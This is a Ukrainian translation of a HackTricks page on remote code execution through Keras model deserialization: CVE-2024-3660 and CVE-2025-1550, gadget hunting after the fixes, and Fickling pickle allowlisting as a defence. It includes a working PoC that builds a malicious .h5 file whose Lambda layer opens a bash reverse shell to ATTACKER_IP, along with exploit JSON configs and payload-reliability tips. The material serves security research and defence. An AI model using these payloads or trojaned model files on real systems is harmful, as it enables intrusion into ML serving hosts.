# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>RCE під час десеріалізації моделей Keras і пошук гаджетів

{{#include ../banners/hacktricks-training.md}}

На цій сторінці узагальнено практичні методи експлуатації конвеєра десеріалізації моделей Keras, пояснено внутрішню будову власного формату .keras і його поверхню атаки, а також наведено набір інструментів для дослідників, які шукають вразливості у файлах моделей (MFV) і гаджети після виправлень.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>Внутрішня будова формату моделей .keras

Файл .keras — це ZIP-архів, що містить щонайменше:<sup>[[1]](#references)</sup>
- metadata.json – загальна інформація (наприклад, версія Keras)
- config.json – архітектура моделі (основна поверхня атаки)
- model.weights.h5 – ваги у форматі HDF5

config.json керує рекурсивною десеріалізацією: Keras імпортує модулі, знаходить класи та функції й відновлює шари та об’єкти зі словників, контрольованих зловмисником.<sup>[[1]](#references)</sup>

Приклад фрагмента для об’єкта шару Dense:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

Під час десеріалізації виконуються такі дії:<sup>[[1]](#references)</sup>
- Імпорт модулів і пошук символів за ключами module/class_name
- Виклик from_config(...) або конструктора з аргументами kwargs, контрольованими зловмисником
- Рекурсивна обробка вкладених об’єктів (функцій активації, ініціалізаторів, обмежень тощо)

Історично це надавало зловмиснику, який створював config.json, контроль над трьома параметрами:<sup>[[1]](#references)</sup>
- Контроль над тим, які модулі імпортуються
- Контроль над тим, які класи та функції знаходяться
- Контроль над аргументами kwargs, що передаються конструкторам/from_config

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – виконання довільного коду через байткод шару Lambda

Першопричина:
- Під час застарілої десеріалізації Lambda відновлювала функцію Python із маршалізованого коду, контрольованого зловмисником: `func_load()` декодує корисне навантаження з base64, викликає `marshal.loads()` і створює `FunctionType`. Байткод створеної функції виконується під час її виклику з Lambda, а завантажувачі до версії 2.13, яких це стосувалося, не застосовували перевірки безпечного режиму до застарілих форматів.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

У власному архіві Keras v3 функція Lambda представлена об’єктом `__lambda__`, поле `code` якого містить маршалізований код у кодуванні base64:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Для власного формату Keras v3 Keras за замовчуванням застосовує `safe_mode=True`. Серіалізовані лямбда-функції Python у `Lambda` блокуються, якщо користувач явно не вимкне захист за допомогою `safe_mode=False`; однак цей захист не поширюється на застарілі формати так само.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- У застарілих форматах (старіших файлах HDF5) або старих кодових базах сучасні перевірки можуть бути відсутні, тож атаки зі «зниженням версії» усе ще можливі, якщо жертви використовують старі завантажувачі.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – імпорт довільних модулів у Keras 3.0.0–3.8.x

Першопричина:
- `_retrieve_class_or_fn` використовував `importlib.import_module(module)` для імпорту модулів за контрольованими зловмисником назвами з `config.json`.
- Вплив: спеціально створений архів `.keras` міг змусити `Model.load_model()` імпортувати вибрані зловмисником модулі та функції Python, спричиняючи побічні ефекти під час імпорту й використовуючи контрольовані зловмисником аргументи, навіть за `safe_mode=True`.<sup>[[1]](#references)[[4]](#references)</sup>

Ідея експлойту:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

Покращення безпеки (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- Список дозволених модулів: імпорт дозволений лише з офіційних модулів екосистеми: keras, keras_hub, keras_cv, keras_nlp
- Безпечний режим за замовчуванням: safe_mode=True блокує небезпечне завантаження серіалізованих функцій Lambda
- Базова перевірка типів: десеріалізовані об’єкти мають відповідати очікуваним типам

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>Практична експлуатація: RCE через Lambda у HDF5 TensorFlow-Keras (.h5)

Розгортання застарілих версій TensorFlow-Keras можуть і досі приймати файли моделей HDF5 (`.h5`). Якщо зловмисник може завантажити модель, яку сервер згодом завантажує або використовує для інференсу, уразливий завантажувач може десеріалізувати шар Lambda з контрольованим зловмисником кодом Python, який потім може виконатися в межах робочого процесу моделі програми.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

Мінімальний PoC для створення шкідливого .h5, у якому Lambda запускає зворотну оболонку, коли цільова система викликає модель:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

Примітки та поради щодо надійності:
- Моменти запуску залежать від формату й робочого процесу; у згаданому описі спостерігали, як корисне навантаження виконувалося двічі під час прогнозування. Вважайте, що побічні ефекти можуть повторюватися, і створюйте ідемпотентні корисні навантаження.<sup>[[7]](#references)</sup>
- Фіксація версій: узгодьте версії TF/Keras/Python із середовищем жертви, щоб уникнути несумісності серіалізації. Наприклад, створюйте артефакти в Python 3.8 із TensorFlow 2.13.1, якщо саме це використовує цільова система.<sup>[[7]](#references)</sup>
- Швидке відтворення середовища:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- Перевірка: безпечне корисне навантаження, як-от os.system("ping -c 1 YOUR_IP"), допоможе підтвердити виконання (наприклад, спостерігаючи ICMP-трафік за допомогою tcpdump), перш ніж переходити до зворотної оболонки.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>Поверхня гаджетів після виправлення в межах списку дозволених модулів

Навіть за наявності списку дозволених модулів Keras і безпечного режиму дозволені викликані об’єкти можуть спричиняти побічні ефекти. Наприклад, `keras.utils.get_file` завантажує URL-адресу й записує файл у налаштоване місце кешу, тож цю функцію варто розглянути під час аналізу гаджетів.<sup>[[1]](#references)[[19]](#references)</sup>

Можлива конфігурація Lambda (перевірте сигнатуру виклику в контрольованому тесті):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

Важливе обмеження:
- `Lambda.call()` завжди передає вхідні дані моделі першим позиційним аргументом, а налаштований `arguments` — іменованими аргументами. Для `get_file` це позиційне значення заповнює `fname`; невідповідність між тензором і шляхом може спричинити збій цього кандидата ще до завантаження, тож це не гарантовано робочий гаджет.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>Дозвіл на імпорт у ML-піклях для моделей AI/ML (Fickling)

У багатьох форматах моделей AI/ML (PyTorch `.pt`/`.pth`/`.ckpt`, артефакти joblib/scikit-learn та інші формати на основі Python) містяться дані Python pickle. Натомість у застарілому шляху Keras Lambda, описаному вище, використовуються байткоди функцій у форматі marshal, тож це окремий ризик десеріалізації. Опкоди pickle можуть виконувати контрольовані зловмисником дії під час десеріалізації, зокрема підміняти моделі або запускати довільний код (RCE), а прості сканери можуть не виявляти нові чи невнесені до списку небезпечні імпорти.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

Практичний захист із безпечною відмовою — перехопити десеріалізатор pickle у Python і дозволити під час розпакування лише перевірений набір безпечних імпортів, пов’язаних із ML. Fickling від Trail of Bits реалізує цю політику та постачається з ретельно підібраним списком дозволених імпортів ML, сформованим на основі тисяч публічних pickle-файлів із Hugging Face.<sup>[[8]](#references)[[13]](#references)</sup>

Модель безпеки для «безпечних» імпортів (узагальнення інтуїтивних висновків із досліджень і практики): символи, які використовуються pickle, мають одночасно відповідати таким умовам:<sup>[[8]](#references)</sup>
- Не виконувати код і не спричиняти його виконання (без скомпільованих об’єктів коду, вихідного коду, запуску команд оболонки, хуків тощо)
- Не отримувати й не встановлювати довільні атрибути або елементи
- Не імпортувати й не отримувати посилання на інші об’єкти Python із віртуальної машини pickle
- Не запускати жодні вторинні засоби десеріалізації (наприклад, marshal або вкладений pickle), навіть опосередковано

Увімкніть захист Fickling якомога раніше під час запуску процесу, щоб перевірялися всі операції завантаження pickle, які виконують фреймворки (torch.load, joblib.load тощо):<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

Практичні поради:
- За потреби хуки можна тимчасово вимикати й знову вмикати:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- Якщо відому надійну модель заблоковано, перевірте символи й розширте список дозволених імпортів для свого середовища:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Fickling також надає універсальні засоби захисту під час виконання, якщо потрібен точніший контроль:<sup>[[9]](#references)</sup>
  - fickling.always_check_safety() — щоб перевіряти всі виклики pickle.load()
  - with fickling.check_safety(): — для перевірок у визначеній області коду
  - fickling.load(path) / fickling.is_likely_safe(path) — для разових перевірок

- За можливості віддавайте перевагу форматам моделей, відмінним від pickle (наприклад, SafeTensors).<sup>[[15]](#references)</sup> Якщо ж pickle необхідно приймати, запускайте завантажувачі з мінімально необхідними привілеями, без вихідного доступу до мережі та з обов’язковим застосуванням списку дозволених імпортів.

Ця стратегія, що ставить список дозволених імпортів на перше місце, доведено блокує поширені шляхи експлуатації ML pickle, зберігаючи високу сумісність. У тестуванні ToB Fickling виявив 100% штучно створених шкідливих файлів і дозволив близько 99% чистих файлів із провідних репозиторіїв Hugging Face.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>Інструментарій дослідника

1) Систематичний пошук гаджетів у дозволених модулях

Перелічіть потенційні викликані об’єкти в keras, keras_nlp, keras_cv, keras_hub і надайте пріоритет тим, що мають побічні ефекти з файлами/мережею/процесами/змінними середовища.<sup>[[1]](#references)</sup>

<details>
<summary>Перелічіть потенційно небезпечні викликані об’єкти в модулях Keras зі списку дозволених</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) Тестування безпосередньої десеріалізації (архів .keras не потрібен)

Передавайте створені вручну словники безпосередньо десеріалізаторам Keras, щоб з’ясувати, які параметри вони приймають, і спостерігати за побічними ефектами.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Перевірка різних версій і форматів

Keras існує в кількох кодових базах і редакціях із різними механізмами захисту та форматами:<sup>[[1]](#references)</sup>
- Вбудований у TensorFlow Keras: tensorflow/python/keras (застарілий, заплановано видалити)
- tf-keras: підтримується окремо
- Мультибекендовий Keras 3 (офіційний): запровадив власний формат .keras

Повторіть тести для різних кодових баз і форматів (.keras і застарілий HDF5), щоб виявити регресії або відсутні механізми захисту.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Пошук уразливостей у десеріалізації моделей Keras (блог huntr)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [PR Keras № 20751 — додано перевірки до серіалізації](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 — виконання віддаленого коду під час десеріалізації Lambda у Keras](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 — довільний імпорт модулів у Keras (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [Звіт huntr — довільний імпорт № 1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [Звіт huntr — довільний імпорт № 2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial — виконання коду Lambda у TensorFlow .h5 із підвищенням привілеїв до root](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Блог Trail of Bits — новий сканер файлів pickle зі штучного інтелекту/машинного навчання Fickling](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling — захист середовищ штучного інтелекту/машинного навчання (README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Корпус тестів сканування pickle у Fickling](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Передумови атак Sleepy Pickle](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [проєкт SafeTensors](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 — шари Lambda у Keras 2 дають змогу виконувати довільний код](https://kb.cert.org/vuls/id/253266)
- [17] [Вихідний код шару Lambda у Keras (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Вихідний код утиліт Python у Keras (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [API Keras `get_file`](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
